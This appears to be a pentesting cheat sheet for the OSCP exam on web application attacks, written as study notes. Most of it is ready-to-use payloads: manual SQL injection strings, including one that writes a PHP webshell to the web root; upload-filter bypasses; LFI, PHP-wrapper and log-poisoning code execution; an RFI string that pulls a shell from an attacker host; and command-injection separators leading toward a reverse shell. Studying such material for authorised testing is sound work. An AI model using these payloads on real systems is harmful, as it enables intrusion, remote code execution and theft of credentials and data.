# Web application attacks

[← Back to index](../README.md)

> **SQLmap is banned** on the exam — you must do SQLi manually. For deep web-vuln methodology (XSS, SQLi, SSTI, XXE, etc.) see the companion [BSCP notes](https://github.com/MrR10/bscp-notes); this page is the OSCP-flavoured subset that lands shells.

## Recon first

```bash
whatweb http://$IP ; curl -sI http://$IP
feroxbuster -u http://$IP -w /usr/share/seclists/Discovery/Web-Content/raft-medium-directories.txt -x php,txt,html,bak
gobuster dir -u http://$IP -w /usr/share/wordlists/dirb/common.txt -x php,txt
ffuf -u http://$IP -H "Host: FUZZ.$DOMAIN" -w subdomains.txt -fs <baseline>     # vhosts
nikto -h http://$IP
```
View source + comments, `/robots.txt`, backup files (`.bak`, `~`, `.old`), and fingerprint the CMS → `searchsploit`.

## Decision flow

```mermaid
flowchart TD
  A["Web app"] --> B{"What do you see?"}
  B -->|login panel| C["Default creds / SQLi auth bypass / brute"]
  B -->|upload feature| D["Upload a webshell"]
  B -->|file/path param| E["LFI / RFI / path traversal"]
  B -->|input into a command| F["Command injection"]
  B -->|known CMS/version| G["searchsploit the CMS"]
  C --> H["Shell / admin"]
  D --> H
  E --> H
  F --> H
  G --> H
```

## Default creds & admin panels

Try `admin:admin`, `admin:password`, product defaults, and creds you've looted. Tomcat `/manager`, Jenkins, phpMyAdmin, Webmin, and routers all have known defaults → often a direct path to deploy a shell (e.g. Tomcat WAR upload).

## SQL injection (manual — SQLmap banned)

```sql
-- detect
' or 1=1-- -     "+OR+1=1-- -
-- auth bypass
admin'-- -
-- UNION (find columns, then extract)
' ORDER BY 5-- -
' UNION SELECT 1,2,3,4,5-- -
' UNION SELECT 1,username,password,4,5 FROM users-- -
-- MySQL file write -> webshell (needs FILE priv + known web root)
' UNION SELECT "<?php system($_GET['c']);?>",2,3 INTO OUTFILE '/var/www/html/s.php'-- -
-- MSSQL stacked -> RCE via xp_cmdshell (see service-enumeration MSSQL)
```

## File upload → webshell

```bash
# upload the right type for the stack (php/aspx/jsp). Bypass filters:
#  - extension: shell.php.jpg, shell.pHp, shell.phtml, shell.php5, shell.asp;.jpg
#  - content-type: set image/png in Burp
#  - magic bytes: prepend GIF89a; to the file
# then browse to it:
curl "http://$IP/uploads/shell.php?cmd=id"
```

## LFI / RFI / path traversal

```bash
# LFI
http://$IP/?page=../../../../etc/passwd
http://$IP/?page=../../../../etc/passwd%00        # null byte (old PHP)
# PHP wrappers
http://$IP/?page=php://filter/convert.base64-encode/resource=index.php   # read source
http://$IP/?page=data://text/plain,<?php system($_GET['c']);?>&c=id      # RCE if allow_url_include
# LFI -> RCE via log poisoning: poison User-Agent with <?php system($_GET['c']);?> then include the log
http://$IP/?page=/var/log/apache2/access.log&c=id
# RFI (allow_url_include=On)
http://$IP/?page=http://$LHOST/shell.php
```

## Command injection

```bash
;id    |id    `id`    $(id)    %0aid    &&id
# if blind, confirm OOB: ; ping -c1 $LHOST   (watch tcpdump) then reverse shell
```

## Common CMS quick wins

- **WordPress:** `wpscan --url http://$IP --enumerate u,ap,at`; weak admin → edit a theme/plugin PHP for RCE.
- **Drupal:** Drupalgeddon (searchsploit). **Joomla:** `joomscan`. **Tomcat:** deploy a malicious WAR via `/manager`.
